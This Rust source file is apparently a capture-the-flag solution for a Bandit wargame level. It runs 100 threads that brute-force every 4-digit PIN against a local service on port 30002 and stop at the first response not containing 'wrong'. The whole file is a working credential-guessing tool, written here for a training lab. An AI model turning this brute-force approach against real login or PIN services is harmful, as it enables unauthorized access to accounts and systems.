use std::io::{Read, Write};
use std::net::TcpStream;
use std::sync::{
    Arc,
    atomic::{AtomicBool, Ordering},
    mpsc,
};
use std::thread;
use std::time::Duration;

const HOST: &str = "localhost:30002";
const PASSWORD: &str = "<bandit24-pwd>";
const NUM_WORKERS: u32 = 100;
const RANGE_SIZE: u32 = 10_000 / NUM_WORKERS;

fn try_pincode(pincode: &str) -> std::io::Result<String> {
    let mut stream = TcpStream::connect(HOST)?;
    stream.set_read_timeout(Some(Duration::from_secs(2)))?;
    stream.set_write_timeout(Some(Duration::from_secs(2)))?;

    let message = format!("{PASSWORD} {pincode}\n");
    stream.write_all(message.as_bytes())?;

    let mut buf = Vec::new();
    let mut chunk = [0u8; 4096];
    loop {
        match stream.read(&mut chunk) {
            Ok(0) => break,
            Ok(n) => buf.extend_from_slice(&chunk[..n]),
            Err(e)
                if e.kind() == std::io::ErrorKind::WouldBlock
                    || e.kind() == std::io::ErrorKind::TimedOut =>
            {
                break;
            }
            Err(e) => return Err(e),
        }
    }

    Ok(String::from_utf8_lossy(&buf).into_owned())
}

fn worker(start: u32, end: u32, found: Arc<AtomicBool>, tx: mpsc::Sender<(String, String)>) {
    for i in start..end {
        if found.load(Ordering::Relaxed) {
            return;
        }

        let pincode = format!("{i:04}");
        let response = match try_pincode(&pincode) {
            Ok(r) => r,
            Err(_) => continue,
        };

        if !response.to_lowercase().contains("wrong") {
            found.store(true, Ordering::Relaxed);
            let _ = tx.send((pincode, response));
            return;
        }
    }
}

fn main() {
    let found = Arc::new(AtomicBool::new(false));
    let (tx, rx) = mpsc::channel::<(String, String)>();

    let mut handles = Vec::new();
    for w in 0..NUM_WORKERS {
        let start = w * RANGE_SIZE;
        let end = start + RANGE_SIZE;
        let found = Arc::clone(&found);
        let tx = tx.clone();

        handles.push(thread::spawn(move || worker(start, end, found, tx)));
    }

    drop(tx);
    for h in handles {
        let _ = h.join();
    }

    match rx.try_recv() {
        Ok((pincode, response)) => {
            println!("FOUND pincode {pincode}");
            println!("{response}");
        }
        Err(_) => {
            println!("Not found");
        }
    }
}
